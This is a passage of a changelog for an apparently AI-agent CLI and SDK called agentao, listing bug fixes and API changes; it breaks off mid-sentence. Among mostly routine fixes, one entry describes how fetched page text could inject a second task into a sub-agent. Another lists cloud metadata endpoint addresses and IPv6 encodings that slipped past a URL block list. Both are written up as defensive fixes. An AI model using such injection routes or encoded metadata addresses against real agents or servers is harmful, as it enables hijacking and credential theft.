- **An unknown top-level flag is refused instead of ignored.** `agentao --bogus` started an interactive session and `agentao -p "…" --jsno` ran the turn, both with the flag silently dropped (the old `agentao --version` was one of these), and so did `init`, `plugin` and `skill`. All of them now print `unrecognized arguments: …` and exit 2, as `agentao run`, `doctor`, `mcp` and `config` already did.
- **Memory recall sees memories saved by another session or process on the same store.** The recall index was rebuilt only when its own `MemoryManager` wrote, so a memory saved by a second ACP session on the same `.agentao/memory.db`, or by a second terminal on the shared `~/.agentao/memory.db`, was in the database but never recalled into `<memory-context>` until this session itself saved one. `SQLiteMemoryStore` now keeps a change counter, bumped by triggers in the database file, and the index rebuilds when it moves. The `<memory-stable>` system-prompt block still changes only on this session's own writes, so the cached prompt prefix stays stable. A host `MemoryStore` can opt in with a `change_version() -> int` method; one without it recalls as before. An empty memory store that reports its version is no longer re-read on every recall.
- **The interactive CLI no longer loops when its input cannot be read.** The loop reported a failed prompt read and read again, so a read that could not succeed repeated thousands of times a second: `agentao </dev/null` on macOS printed `Error: [Errno 22] Invalid argument` without end, and an empty pipe printed an empty `Error:` the same way. Ctrl-D on an empty line printed one empty `Error:` and kept the session open. The end of input (Ctrl-D, or the end of piped input) now ends the session like `/exit`; an input that cannot be read at all prints `Cannot read input: …` and exits 1.
- **A skill installed from a repository subdirectory records its own version.** `agentao skill install owner/repo:skills/pdf`, and `owner/repo` when the installer picks the single subdirectory holding `SKILL.md`, recorded the version in the repository root's `skill.json` instead of the package's. The installer now reads the version from the selected package after locating it, on install and on update; a package with no `skill.json` records no version rather than the root's. A version already recorded wrongly is corrected by the next update that brings a package `skill.json`. `GitHubSkillSource.fetch()` no longer reads a version (`FetchResult.version` is `""`).
- **`glob` and the Python fallback of `search_file_content` preserve recursive directory prefixes.** `src/**/test.py` searches within `src` without including unrelated `other/src` paths. Common leading `**/` patterns and literal prefixes retain the existing host `FileSystem.glob(..., recursive=True)` call shape.
- **Regex searches in git repositories use Perl/Python-style syntax.** `git grep -P` handles `\d`, `\w`, `\s`, `\b`, inline flags, alternation, grouping, `+` and `?` consistently with the other backends. A git build without PCRE support uses the existing ripgrep/Python fallback. Literal searches retain fixed-string mode.
- **Editing a file with a long name no longer fails with `ENAMETOOLONG`.** Atomic writes use a fixed short temporary prefix in the target's directory, so a valid target name near the filesystem limit does not overflow the temporary name.
- **An overflowing `replay.max_instances` no longer crashes startup or `agentao doctor`.** A JSON number such as `1e309` now falls back to the default count of 20 while preserving the other replay settings, and the diagnostic command reports the invalid count as an error.
- **A network call blocked by the macOS sandbox gets the `[Sandbox hint]`.** Under a profile that blocks the network, a blocked call usually fails as a DNS error (`Could not resolve host` from curl and git, `getaddrinfo ENOTFOUND` from Node, `nodename nor servname provided` from Python), which matched none of the hint's markers, so the model debugged the command instead of asking the user to relax the sandbox. These now get the hint, but only when the profile blocks the network (`readonly`, `workspace-write-no-network`, or a custom profile with a `(deny network…)` rule or `(deny default)` and no `(allow network…)`), because an ordinary DNS failure looks the same. `SandboxProfile` has a new `denies_network` field, read from the profile when it is resolved.
- **`agentao.log` records each tool result once.** A `role: tool` message in a request was written twice, as `Content (N chars)` and again as `Result (N chars)`, so every tool result appeared twice in each request that carried it. The `Tool: <name> (call_id=…)` line now comes right after the message header, and the result is written once, as `Content`. For a message with multimodal content, a user message with an image or such a tool result, the log lists the parts and writes each text part in full; inline image data is never written. Before, the text of an image turn's user message was not logged at all.
- **The warning for an unopenable user memory store says what happens.** It said user-scope memory was disabled for the session, but `MemoryManager` saves a user-scope write to the project store when it has no user store (#260). It now says that user memories are not read and that user-scope writes go to the project store. The behaviour is unchanged; the developer guide (2.2, 5.5) now describes it the same way.
- **A stable memory that does not fit `<memory-stable>` can be recalled again.** The stable block shows the stable entries (decisions, constraints and the like) that fit its 2,000-character budget, and dynamic recall leaves out what that block shows. Recall left out every stable entry instead, including the ones the budget dropped, so with many long stable memories some reached the model through neither block. Recall now leaves out only the entries the block shows. `MemoryPromptRenderer.fit_stable_records()` returns them; the rendered block is unchanged.
- **A JSON integer longer than 4300 digits is treated as malformed JSON everywhere.** Since Python 3.11 (and 3.10.7), `json.loads` refuses to convert such a literal with a plain `ValueError` rather than `JSONDecodeError`, and every handler that caught only `JSONDecodeError` let it through. In `.agentao/settings.json` it crashed startup, `/replay on|off` and `agentao doctor`. In a model's tool-call arguments it raised out of the step that records the assistant message instead of becoming `{}`. On an ACP line it got no reply at all, so a client waited forever on that request. Each now takes the path malformed JSON already takes: a warning and the default, an `Invalid JSON` finding, a parse-failure tool result, a `-32700` reply. The same holds for hook stdout, `permissions.json` (a `PermissionConfigError`), `mcp.json`, plugin manifests, saved sessions, replay files and the skill files. The new `agentao.json_parse` module converts the error, pointing at the literal; Python's limit itself is unchanged. (#495)
- **`/replay on` and `/replay off` no longer overwrite a `settings.json` they cannot read.** When the file was malformed JSON or not a JSON object, startup ignored it with a warning, but the toggle then replaced the whole file with `{"replay": {...}}`, deleting every other setting. They now print `Could not persist replay setting: …` and leave the file unchanged; `save_replay_enabled` raises the new `agentao.replay.ReplaySettingsError`. `/mode` rewrote the file the same way when persisting the mode; it now prints `Mode not saved: …` and leaves the file unchanged, and the mode still applies for the session. A non-finite `replay.max_instances` (`1e309`, which reads as infinity) used to be written back as the non-standard `Infinity`; it is now written as the count in effect, 20, and any other non-finite number in the file makes the toggle refuse rather than write invalid JSON. (#495)
- **`/mcp add` no longer overwrites an `mcp.json` it cannot read.** Startup ignored a project `.agentao/mcp.json` that was malformed JSON, not a JSON object, or held an integer over 4300 digits, and `/mcp add` then saved `{"mcpServers": {<new server>}}` over it, deleting every server and key already in it while reporting `Added MCP server`. With `mcpServers` present but not an object it raised `TypeError`. `/mcp add` and `/mcp remove` now print `MCP server '<name>' not added|removed: … was not changed …` and leave the file alone. `save_mcp_config` raises the new `agentao.mcp.config.McpConfigWriteError` in those cases, and also, rather than writing the non-standard `Infinity`, when the file holds a non-finite number such as `1e309`, or a lone surrogate such as `"\ud800"`, which used to fail mid-write and leave the file empty. A write error such as a permission failure is now printed rather than raised. (#497)
- **`"replay.max_instances": true` no longer prunes all but one replay.** `max_instances` was read with `int()`, and `int(True)` is 1, so `true` kept only the newest recording and deleted the rest at the next prune, while `agentao doctor` reported nothing. A JSON `true` / `false` is now ignored like any other value that is not a count: 20 is used, and doctor reports an error. Other values keep the count they have today, because ignoring them would fall back to 20 and prune *more*; doctor now warns when one is converted: a number given as a string (`"50"`) or a fraction that is cut off (`2.9` → 2). Runtime and doctor share one reading, `replay.config.check_max_instances`, so their verdicts cannot drift apart again.
- **`agentao run`, ACP and embedding hosts now warn about a `settings.json` whose top level is not an object.** `build_from_environment()` ignored a file such as `["mode", "full-access"]` without a word, while the interactive CLI warned about it. Both now read the file through the same function as `/replay` and `/mode`, so all paths reject the same files and log `Ignoring <path>: top-level value must be a JSON object, got list`. Which settings take effect is unchanged. A `settings.json` that is not a regular file (a directory, or a named pipe, which hung startup of every entry path in `read_text`) is now ignored with a `not a regular file` warning, and `/mode` and `/replay on|off` refuse to write over it. When `.agentao` has no search permission, the `settings.json` read now warns instead of raising `PermissionError`; startup still stops at `permissions.json`, which fails closed.
- **No config file read can block startup on a named pipe.** `skills_config.json`, the skill registry, `plugins_config.json`, a plugin's `.mcp.json` or `mcpServers` file, the user LLM login file and `acp.json` were read with a plain open, which waits for a writer when the path is a FIFO. They now open without blocking, and a path that is not a regular file gets each file's own unreadable-file handling: a warning and the default, `AcpConfigError`, or a refused write. `mcp.json` and the `agentao doctor` reader used to treat such a path as missing; they now report it (doctor as `unreadable`).
- **A bad `mcpServers` file reference no longer rejects the whole plugin.** When a plugin manifest named a `mcpServers` file that was missing, malformed or not an object, the warning for it raised `ModuleNotFoundError` (it imported `PluginWarning` from a module that does not exist), and `load_plugins` dropped the plugin with its skills, hooks and commands. A top-level JSON list raised `AttributeError` the same way. The plugin now loads, with a warning and no MCP servers from that file.

---

## [0.5.12] — 2026-10-09

### Added

- **`COMPACTION_STARTED` event, and the CLI shows automatic compaction.** A compaction during a turn showed `Thinking…` for as long as the summarizer ran, up to a minute, because the runtime reported a compaction only once it was over. The new event (`trigger`, `kind`, `reason`) fires just before a `full` compaction calls the summarizer and only then, so every start is followed by a `COMPACTION_SETTLED` for the same attempt unless the turn is cancelled. It is live only and not recorded to replay. The CLI uses it to show `Compacting context (12s)` in place of `Thinking…`, then `Context compacted · 54 → 19 messages · 14s`. (#491)
- **`Agentao(permission_mode=...)`** — `"read-only"`, `"workspace-write"` or `"full-access"` builds `PermissionEngine(project_root=working_directory, rules=[])` in that mode, so a host that only wants a posture imports nothing permission-related. It reads no permission file (`rules=None` would run the loader). The agent starts in that mode with both read-only switches set and **no event emitted**: a starting state is not a switch. Later `set_permission_mode()` calls are recorded as before. `"plan"` is refused (`ValueError`): the plan preset without a plan session would deny without telling the model it is planning. Default `None` builds no engine, as before. Passing it together with an explicit `permission_engine=` raises `ValueError`. `build_from_environment(permission_mode=...)` applies the mode to the engine the factory loads from the permission files, so the user's rules stay, and starts the agent in it just as silently. Both refuse a bad mode before opening any store.
- **`Agentao.set_permission_mode()` accepts the mode's string value**, the vocabulary `ActivePermissions.mode` already uses. An unknown string raises `ValueError`, another type `TypeError`. The enum is still accepted, and the return value is unchanged: the previous mode as `PermissionMode`.
- **`CancellationToken` is exported from `agentao.host`** — the same class as `agentao.cancellation.CancellationToken`, now on the stable surface. `PermissionMode` is deliberately not exported; strings are the public spelling.
- **`dir(agentao.host)` lists its lazy exports** (`Tool`, `AsyncToolBase`, `RegistrableTool`). It imports nothing to do so.
- **`Agentao.astream(prompt, *, max_iterations=100, images=None, cancellation_token=None)`: streaming text on the stable contract.** It runs one turn and yields `TextDelta` items as the assistant's text streams, then the turn's `TurnOutcome`; both types are exported from `agentao.host`. The deltas are for display: every LLM call in the turn streams, including one that ends in tool calls, so joined deltas are not the answer — `TurnOutcome.text` is, checked with `is_answer`. The outcome is bound to the call, even when several callers share the agent. Close the stream with `contextlib.aclosing` when leaving early: closing it, or cancelling its task, cancels the turn and waits for cleanup like a cancelled `arun()`, while after a bare `break` the turn is not closed until the generator is garbage-collected or the loop shuts down, and once its queue is full it stalls there, still holding the agent. It subscribes to the agent's transport and never replaces it; a transport without `subscribe()` raises `TypeError` before the turn starts. Reasoning text and tool events are not in the stream, and neither type is a `HostEvent` or enters replay.
- **`Agentao`'s public methods and properties are all annotated.** `events()` now returns `AsyncGenerator[HostEvent, None]` (so `contextlib.aclosing(agent.events())` type-checks) and `active_permissions()` returns `ActivePermissions`, so a host type-checking its own code gets the contract's types from the first call a guide shows instead of `Any`. The observer methods, `add_message`, `clear_history`, the `transport=` argument and the `memory_manager` / `compaction_coordinator` properties are annotated too. `transport=` is typed as the new `agentao.transport.CoreTransport`: the four methods the runtime calls, which `Transport` now extends with `subscribe()`, so a custom transport without `subscribe()` type-checks there; only `astream()` needs it. Runtime behaviour is unchanged, and `agent.py` loads no new module at runtime. `tests/test_host_typing.py` now checks a strict host's use of these methods.
- **`with Agentao(...) as agent:` and `async with ...`, plus `Agentao.aclose()`.** The block closes the agent on the way out, error or not, and hands back the agent itself (with its subclass type). `aclose()` runs `close()` on a thread of its own, like the `await asyncio.to_thread(agent.close)` the guides already recommended, so the MCP disconnect does not block the event loop, except that cancelling the `await` never keeps `close()` from running; `async with` uses it. Neither waits for or cancels a turn in progress, so end the agent's turns first. Exceptions from the block propagate. `close()` is still safe to call more than once, and calls from different threads are now serialized: a cancelled `aclose()` leaves `close()` finishing on its worker thread, and a second `close()` waits for it rather than running the teardown beside it. `close()` is still the way to close an agent that outlives one block.

### Changed

- **`/compact` shows that it is working, and how long it took.** The summarization call can take a minute, and the CLI printed nothing until it returned, so it looked hung. It now shows a `Compacting context (12s)` spinner with a running clock, as codex does, and the result line ends with the total time (`… (6.4% of window) · 14s.`); the no-change and cancelled lines carry it too.
- **ACP image blocks are checked by their bytes, and the forwarded `mimeType` is the one the bytes show.** `session/prompt` used to check only that the declared `mimeType` started with `image/`. Now the decoded data must be PNG, JPEG, GIF or WEBP, or the request fails with `-32602` `INVALID_PARAMS`. That includes SVG, BMP, HEIC and other image types declared honestly, and compressed data. A supported image under a wrong label (`image/png` over JPEG bytes, `image/jpg`) is forwarded as the type its bytes show, with a warning in `agentao.log`. This matters more than one failed request: the image message enters history before the model is called, and a provider error the runtime does not recognise as "image unsupported" leaves it there, so a bad image failed that turn and every later turn in the session. A client that sent such an image now gets an error on that prompt, and the session stays usable. (#477)
- **`close()` releases only the managers the agent built.** It used to disconnect an `mcp_manager=` and close a `memory_manager=` the host passed in, though such a manager is the host's and may be shared with other agents; it also released whatever the `mcp_manager` / `memory_manager` attributes held at the time, so a manager a host assigned after construction was closed and the one the agent built was not. `close()` (and `with`, `async with`, `aclose()`) now disconnects the MCP manager and closes the memory manager the agent built itself, whatever the attributes hold, and leaves injected or assigned ones alone. A host that relied on `close()` to release a manager it passed in now calls `disconnect_all()` / `close()` on it. `build_from_environment()` hands the memory manager it builds to the agent, and a sub-agent owns its transient memory store, so both are still released by `close()`; a sub-agent whose construction fails now closes that store too.
- **`TurnOutcome` is defined in `agentao.outcome`**, a standard-library-only module, and exported from `agentao.host`. `agentao.TurnOutcome` and `agentao.runtime.outcome.TurnOutcome` are the same class. `from agentao import TurnOutcome` no longer loads the chat loop and the LLM client, which the comment beside it had always claimed.
- **Stricter types for two `Agentao` members** (runtime behaviour unchanged; a strict host may see new mypy errors). `compact(reason=)` is typed as `ManualCompactionReason` (`agentao.compaction.types`, new): `Literal["manual_cli", "api_overflow", "compression_threshold"]`, the three reasons it documents, rather than `str`, so a plain `str` variable or a reason that belongs to another rung no longer type-checks there. The `agent.transport` attribute is now typed `CoreTransport` as well (it was `Any`), so a strict host that subscribes calls `subscribe()` on the transport object it constructed, whose class it knows, rather than through `agent.transport`. An `isinstance(t, Transport)` check would satisfy the type checker but proves nothing at runtime: it passes for a `ReplayAdapter` (what `agent.transport` is with replay enabled), whose `subscribe()` registers nothing when the transport it wraps has none, and for a class that subclasses `Transport` explicitly without defining `subscribe()`, which inherits the protocol's no-op stub.

### Deprecated

- **`Agentao.add_event_observer` / `Agentao.remove_event_observer`.** Both now emit `DeprecationWarning`; use `add_host_event_observer` / `remove_host_event_observer`, which they already forwarded to. Behaviour is otherwise unchanged, and they will be removed in a later minor release. `agentao run` no longer calls them.

### Fixed

- **An image the provider refuses no longer breaks every later turn.** The image message enters history before the model is called. When the provider refused it, only the error reply was appended, so every later request sent the image again and failed the same way, for the rest of the session and after `/resume` or ACP `session/load`. The image fallback did not help: of 17 image rejections measured on 2026-10-09 across Anthropic, OpenAI (both wires), Gemini and Qwen, it recognised none. Now, when a request that carries an image fails with a 400, 413 or 422 whose body mentions an image, every image part in history is replaced with a note saying it was removed after the provider rejected it. That includes earlier turns' images, since the provider does not say which one it refused. Each message keeps its role, text and other parts, and the note never contains the image data. The turn ends with the `[LLM API error: …]` notice plus a line asking to re-attach the image, switch model or continue from the text; it does not retry without the image. Auth, rate-limit and server errors, a 400 that does not mention an image, a tool-schema 400 about a parameter named `image`, and a 400 whose every "image" sits in a run of words echoed from the conversation's user or tool text, a whole line of it or at least five words (a gateway echoing "please describe this image" back, #486; assistant text does not count, since the model and the turn-ending error replies restate refusals, and a few shared words such as a user asking about "could not process image" do not make a later refusal an echo) leave history alone. A genuine context overflow never removes images, even one that mentions them ("…including 3 images"): it compacts, and if the host declines that or history cannot shrink, the context-length error is returned with history untouched. A `data:` URL the provider echoes back is cut from the saved error text. A related fix:
  - **Switching to a text-only model after an image turn.** Every later turn used to fail, because the non-vision fallback was armed only on the turn that attached the image. When that error is a 400, 413 or 422, it now also replaces images left from earlier turns, with a note that the current model does not accept image input, and retries; a 429 or 5xx that happens to say "vision … not supported" leaves them. The image turn's own `<attachment …/>` degradation is unchanged.

  Both rewrites emit a new `IMAGES_REMOVED` event (`reason`, `images_removed`, `message_indices`), recorded in replay as `images_removed`; replay schema is now **1.4** (`schemas/replay-event-1.4.json`). Replay's delta capture records only the messages a turn adds, so before this event an in-place rewrite never appeared in a replay. (#480)

- **An image URL the wire cannot send no longer breaks every later turn.** On the `anthropic-messages` wire an image part whose URL is neither a base64 `data:` URL nor an `http(s)` URL, and on `openai-responses` one with a missing or empty URL, made the adapter raise before sending. The part stays in history, so every later turn raised the same way. Such a part can only come from a host writing `agent.messages` or a session file edited elsewhere; `chat(images=...)` always builds a `data:` URL. The request now carries `[Image omitted: its URL cannot be sent to the model, so it cannot be viewed.]` in its place and `agentao.log` gets a warning; history is left as written. Other content-part types this wire cannot express still raise. (#485)

- **Qwen parameter errors misread as context overflow.** DashScope's generic `InternalError.Algo.InvalidParameter` code was in the overflow table, but DashScope sends it for every invalid parameter: a refused image, a `temperature` or `max_tokens` out of range, a bad message role. Each of those ran a full compaction (an LLM summarisation that rewrote history) and then the minimal-history rung, and failed anyway. The code is no longer read as an overflow; DashScope's real overflow, `Range of input length should be [1, N]`, is matched by its own phrase, and seven Qwen models measured on 2026-10-09 all word it that way. (#484)

- **ACP image blocks accept the spec's `annotations` and `_meta`, and the published schema describes the optional prompt fields.** `session/prompt` refused an image block carrying `annotations` or `_meta` with `-32602`, though ACP defines both as optional and the same keys were already accepted and ignored on text and resource_link blocks. They are now accepted and ignored on image blocks too, and reach neither the model nor any configuration. `docs/schema/host.acp.v1.json` gains the spec's optional fields: `annotations` (a new `AcpAnnotations` definition) and `_meta` on all three prompt blocks, `description` / `mimeType` / `size` on resource_link, and `_meta` on the request, such as the spec's own `traceparent` example. These are added optional fields, so the schema version is unchanged. This is a partial compatibility fix: an image block's `uri`, which ACP also defines, is still refused, and so is any key the spec does not define. The runtime does not validate the ignored fields; the schema describes their valid form. Unknown keys on text and resource_link blocks and on the request are still ignored at runtime while the schema forbids them. (#479)

- **`/image` labels an image by its bytes, and refuses formats the model APIs do not take.** The MIME type used to come from the file name alone, so `shot.png` holding JPEG bytes, or `fake.png` / `shot.png.gz` holding a gzip of a PNG, was staged as `image/png` and the next request failed with a 400. The staged type now comes from the file's leading bytes. Only PNG, JPEG, GIF and WEBP are accepted, the formats every supported wire takes inline (OpenAI documents GIF support as non-animated only; an animated GIF is still staged). A compressed file is refused with its encoding (gzip, bzip2, xz, zstd, compress, or brotli read from a `.br` suffix) and a request to decompress it first. Anything else is refused as unsupported content: SVG, BMP, TIFF, ICO, HEIC/HEIF, AVIF and JPEG XL used to be staged by name and are now refused before the request. The file name is still checked first, so `notes.txt` is refused without being read; a `.webp` name now passes that check on Python 3.10–3.12, whose built-in type table lacks it. (#464)

- **One bad entry or an unreadable `skills_registry.json` no longer erases every managed-skill record.** The registry is the file `agentao skill install|update|remove|list` keep. Before, one entry it could not read — a non-object value, or a field this version does not know, so any older agentao touching a newer registry — or an unreadable file emptied the in-memory registry silently, and the next install or remove wrote back only its own record. The skill directories stayed, but unmanaged, so reinstalling needed `--force`. Now an unusable entry (not an object, a required field missing or not a string, a `name` other than its key, an `install_dir` that is not an absolute path) is skipped with a warning naming it and kept in the file. Unknown fields and unknown top-level keys are kept too. A missing `version`, `revision`, `etag` or `installed_at` reads as `""`. A file that cannot be read as a whole — invalid JSON, not UTF-8, too deeply nested, a top level or `skills` member that is not an object (`[]`, `{"skills": null}`, which used to crash skill commands), or a directory — loads as empty with a warning and is **never overwritten**: install, update and remove refuse with an error naming the file until it is fixed or moved aside, and install and update refuse before downloading anything. Saving now re-reads the file under the lock, changes only the names this command added or removed, and swaps the file in atomically, so two concurrent commands no longer drop each other's skills (for the same name, the last save wins) and a reader never sees a half-written file. `agentao skill remove` now updates the registry before deleting the directory, so a refused save leaves both in place, and deletes the directory only if it is inside that scope's `skills/` directory: a project registry can arrive with a cloned repository, and an `install_dir` pointing elsewhere is now left on disk with a notice instead of being passed to `rmtree`. The rewritten file keeps its existing permissions (a new one gets `0644`). (#462, folds in #458 by @xiehuanyi)

- **A hook `timeout` outside the integer range no longer breaks hook loading.** `"timeout": 1e309` is valid JSON and loads as infinity, which `int()` refuses with `OverflowError`; both hook-file shapes (`agentao-v1` and `claude-code@profile-1`) caught only `ValueError` / `TypeError`, so the error escaped hook collection instead of becoming a plugin warning. It now takes the same path as any other invalid timeout: a warning, and the event's default timeout.

- **Malformed persisted goal state falls back to an empty goal.** Non-object JSON, overflowing integer fields and non-finite elapsed time in `.agentao/goal.json` no longer crash loading or duration display.

- **`/image` prints filenames literally.** Filenames use literal Rich text in staging, listing and error messages, so names containing brackets remain visible and cannot break an error message with an unmatched closing tag.

- **Search results preserve Unicode line separators inside matched text.** The Git and ripgrep output formatter now splits on physical line endings, so U+0085, U+2028 and U+2029 do not create phantom matches or rewrite file content in the result.

- **Replay inspection keeps valid records when a crash truncates a UTF-8 character.** Decode each JSONL record independently, so an incomplete or invalid UTF-8 record is skipped without losing earlier or later events in listings and readers.

- **One unreadable replay file no longer stops replay listing, lookup or retention.** `list_replays`, `open_replay` (finding a session's latest instance) and retention sorted `.agentao/replays/*.jsonl` by `stat()` and raised on the first entry whose `stat()` failed — a dangling symlink, or a file another process pruned between listing the directory and reading its metadata. `/replay list` and `/replay prune` failed, and because `ReplayManager` swallows a pruning error at session start and end, automatic retention silently deleted nothing while such an entry was present, so the directory grew past `replay.max_instances`. Those entries are now skipped and the rest keep their oldest-first order; a skipped entry is neither counted nor deleted. (#459)

- **A transport whose `ask_user` takes only the question works again with the built-in `ask_user` tool.** The tool reached the transport through `lambda *a, **kw: agent.transport.ask_user(*a, **kw)`, so the signature check that keeps a one-argument callback working (`invoke_ask_user_callback`) saw the lambda's `**kw` and forwarded all four structured hints, and such a transport raised `TypeError: ... unexpected keyword argument 'header'` the first time the model asked. The check now runs against the transport method itself, for the parent's tool and for a sub-agent's questions. `AskUserTool(ask_user_callback=...)`, `SdkTransport` and `ReplayAdapter` already worked this way. A sub-agent's questions also keep their hints now: `build_compat_transport`'s `ask_user` took only the question, so `header` / `options` / `multiple` / `allow_custom` were dropped before reaching the parent; it now forwards them through the same check. The same holds for a host's own `build_compat_transport(ask_user_callback=...)`: a callback that accepts the hint keywords (or `**kwargs`) now receives them, where it used to get the question alone; a one-argument callback is unaffected.
- **Host events from one session stay in order when a host publishes from the event loop.** When a subscriber's queue was full, an older event waited on a task for space; the moment the consumer took one, a newly published event could take the freed slot synchronously and overtake it (`a, b, c, d` arrived as `a, b, d, c`). `EventStream.publish` now queues an on-loop event behind any unfinished older delivery, and still delivers directly when there is no backlog. Finished deliveries no longer count against the pending cap. (#425)
- **`build_from_environment(replay_config=None)` turns replay off.** An explicit `None` used to read the `replay` block of `.agentao/settings.json` anyway, the same as leaving the argument out, so a host that passed `None` to disable replay still recorded whenever that file enabled it. `None` now disables replay the way `bg_store=None` and `sandbox_policy=None` disable theirs: no `ReplayManager` is attached and the file's `replay` block is not read, as with a bare `Agentao(...)`. Leaving `replay_config` out still reads the file, and `ReplayConfig(enabled=False)` still works. A host that passed `None` and relied on the file now gets no recording; to keep it, leave the argument out.
- **A constructor that raises no longer leaves MCP connections running.** `Agentao(...)` connects MCP servers before it finishes wiring, and a later failure (an unknown name in `enabled_tools=`, for one) used to leave the connections and their loop thread running: the caller never got the object, so could not call `close()`, and `with Agentao(...)` never reached `__exit__`. The constructor now disconnects the MCP manager and closes the memory stores it built itself before the exception propagates; an `mcp_manager=` or `memory_manager=` the caller passed in is left alone, since the caller still holds it. `build_from_environment()` closes the memory manager it built in the same case. A tool-registration failure inside MCP setup likewise disconnects the manager it just connected.
- **`close()` closes `agentao.log`.** Without `logger=`, `Agentao(...)` opens `<working_directory>/agentao.log` and kept it open after `close()`, so a host that ran the agent in a temporary directory could not delete it on Windows (`PermissionError: [WinError 32]`). `close()` — and `with`, `async with`, `aclose()`, and a constructor that raises — now detaches and closes the file handler of an `LLMClient` the agent built itself. New `LLMClient.close()` does the same for a client a host builds and passes as `llm_client=`; `Agentao.close()` leaves such a client alone. Log lines written after `close()` no longer reach the file, and one already on its way through the handler when `close()` runs (a background thread's) is dropped rather than reopening it. With several agents in one process (an ACP server's sessions), closing the agent whose `agentao.log` is in use hands file logging back to the most recently built agent still open, in its own `agentao.log`, instead of ending it for all of them.

---

## [0.5.11] — 2026-10-05

### Added

- **Two accounts on one MCP server URL: `oauth.profile`.** OAuth
  credentials were stored one per server URL, so two `mcp.json` entries
  pointing at the same URL, or two projects connecting to it, shared
  whichever account logged in last. An entry can now set
  `"oauth": {"profile": "<name>"}` to get its own stored login for that URL.
  `/mcp login` / `agentao mcp login`, `logout`, token refresh and the
  re-check after a login in another process all use the entry's profile.
  An entry with a profile never falls back to the URL's no-profile login.
  Entries without a profile are unchanged: existing logins keep their file
  and nobody is logged out by the upgrade. See
  `docs/reference/configuration.md` and `docs/design/mcp-oauth.md` §6.4.

### Changed

- **Writes to credential files ask in `workspace-write`.** `write_file` and
  `replace` on `.env`, `.env.*`, `*.pem` or `*.key`, at any depth and in any
  case, now ask instead of being auto-allowed, the same way writes into
  `.git` and `.agentao` already did. A write there can replace a key or plant
  a variable the next run loads. `.env.example`, `.sample`, `.template` and
  `.dist` are templates committed without secrets and are still allowed.
  `full-access` is unchanged, and a project rule that allows the path still
  wins.
- **An unset or empty variable in an MCP server's `headers` or
  `oauth.client_secret` keeps that server from connecting.** It used to
  expand to an empty string: `"Authorization": "Bearer ${TOKEN}"` with
  `TOKEN` unset (or exported as `TOKEN=`) sent `Bearer `, and since an
  `Authorization` header turns OAuth off, the 401 that followed said nothing
  about the variable. The server, and `/mcp login`, now report an error
  naming it. An unset variable in `env` or `args` still expands to an empty
  string, now with a warning naming it.
- **Long and non-ASCII MCP tool names get a stable hash suffix, and a
  collision is refused.** A name over 64 characters, such as
  `mcp_github_enterprise_list_repository_collaborators_with_permissions`,
  failed every request on Chat Completions, which caps function names at 64.
  It is now cut and ends in an 8-character hash of the original server and
  tool names. A server or tool name with non-ASCII characters gets the same
  suffix, since `查询` and `搜索` both used to become `__`. Every other name is
  unchanged, so permission rules keep matching. Two tools that still map to
  one name (`my-srv` and `my_srv`) used to leave the second registered in
  place of the first; now the first keeps the name and the second is left out
  with an error in `agentao.log`.

### Fixed

- **A shell command that prints a line now and then is no longer killed as
  idle.** The foreground shell read each pipe in 4 KiB blocks and waited for a
  block to fill, so output shorter than that reset neither the inactivity
  timeout nor the live output stream: a command printing a line every few
  seconds was killed after `timeout` seconds while it was still talking, and
  its output appeared only then. Output is now read as it arrives, and a
  multi-byte character split across two reads is no longer shown as `�` in
  the live stream.
- **Cancelling a turn stops a running shell command or MCP call.** The
  turn's cancel (Ctrl+C, ACP `session/cancel`, `CancellationToken.cancel`)
  reached the LLM stream, async tools and sub-agents, but a foreground shell
  command ran on to its end or timeout, and an MCP call waited for the server
  — with no `timeout.request`, indefinitely. The command's process tree is
  now killed and the MCP call abandoned (mcp 2.x then sends the server
  `notifications/cancelled`; 1.x does not), and both are reported as
  cancelled — a shell command with what it had printed before the kill. `ShellRequest.cancellation_token` and `ShellResult.cancelled`
  carry this to a host's `ShellExecutor`; one that ignores them behaves as
  before.
- **A context overflow worded the way vLLM, Bedrock Mantle or Anthropic word
  it now triggers compaction.** `exceeds the max_model_len`,
  `prompt tokens (N) exceed model maximum (M)`,
  `exceed customer model maximum`, `too many total text bytes`,
  `Input length exceeds context window` and
  `input and output tokens exceed your context limit` were not recognised,
  so the turn ended as an LLM error, uncompacted, and so did every turn after
  it.
- **A fetched page can no longer write a sub-agent a second task.** The
  parent conversation excerpt given to a sub-agent kept each message's line
  breaks, so text in a `web_fetch` or file result could open a line with
  `[user]:` or `[Your Task]`. Continuation lines are now indented.
- **`web_fetch` returns plain text, JSON and source files as they are.**
  Every body was parsed as HTML, so `#include <stdio.h>` lost its header name
  and `if (a<b && c>d)` became `if (ad)`. A `text/*` body other than HTML or
  XML, JSON (including `+json` types), JavaScript, YAML or TOML is now
  returned unparsed. A body with no `Content-Type` is still parsed.
- **A `---` inside a frontmatter value no longer ends the block.** In
  `SKILL.md`, agent definitions and plugin files, `description: a---b` was
  read as `a`, and the rest of the block became part of the body, with no
  warning. The closing `---` must now be a line of its own.
- **A tool call left unanswered in history no longer breaks every later
  request.** agentao answers such calls when a turn ends, but history a host
  wrote into `agent.messages` itself could still carry one, and a strict API
  then rejected every request. Unanswered calls are now also answered when a
  turn starts.
- **A session on Claude Fable 5.1, Opus 5.5 or Sonnet 5.5 no longer ends when
  the system prompt or tool list changes.** These models bind each thinking
  block to the `system` text and tools it was produced under, and on accounts
  created on or after 2026-08-31 a replayed block is rejected with a 400
  ("The block is bound to a different conversation") once either changes —
  which agentao does mid-session (a skill install, an `AGENTAO.md` edit,
  `/goal` adding `update_goal`). The `anthropic-messages` wire now re-sends
  once with `thinking.block_binding.prefix_mismatch_behavior: "drop_block"`
  and the `thinking-binding-controls-2026-08-01` beta header, and keeps asking
  for the drop until the model changes. A `block_binding` set in
  `LLM_EXTRA_BODY`, or a thinking type other than `adaptive`, is left alone.
  The error text, the drop and the header requirement were observed on
  `api.anthropic.com` (`docs/design/llm-api-adapters.md`, *Live results*).
- **`web_fetch` no longer reaches cloud metadata endpoints in encodings the
  URL policy missed.** On Python 3.12.0 these all passed:
  Azure WireServer `168.63.129.16` (a public address), Oracle Classic
  `192.0.0.192`, and `169.254.169.254` written as RFC 8215 local-use NAT64
  (`64:ff9b:1::/48`), ISATAP (`::5efe:a.b.c.d`) or IPv4-compatible
  (`::a.b.c.d`). The policy now decodes those IPv6 forms, refuses a fixed
  table of non-public ranges so the verdict no longer depends on the
  interpreter's `ipaddress.is_global`, and refuses a list of metadata
  endpoints (AWS, ECS, EKS, Azure, GCP, Alibaba, Oracle, Scaleway; IPv4 and
  IPv6) in every encoding. `AGENTAO_WEB_FETCH_ALLOW_CIDRS` opens a metadata
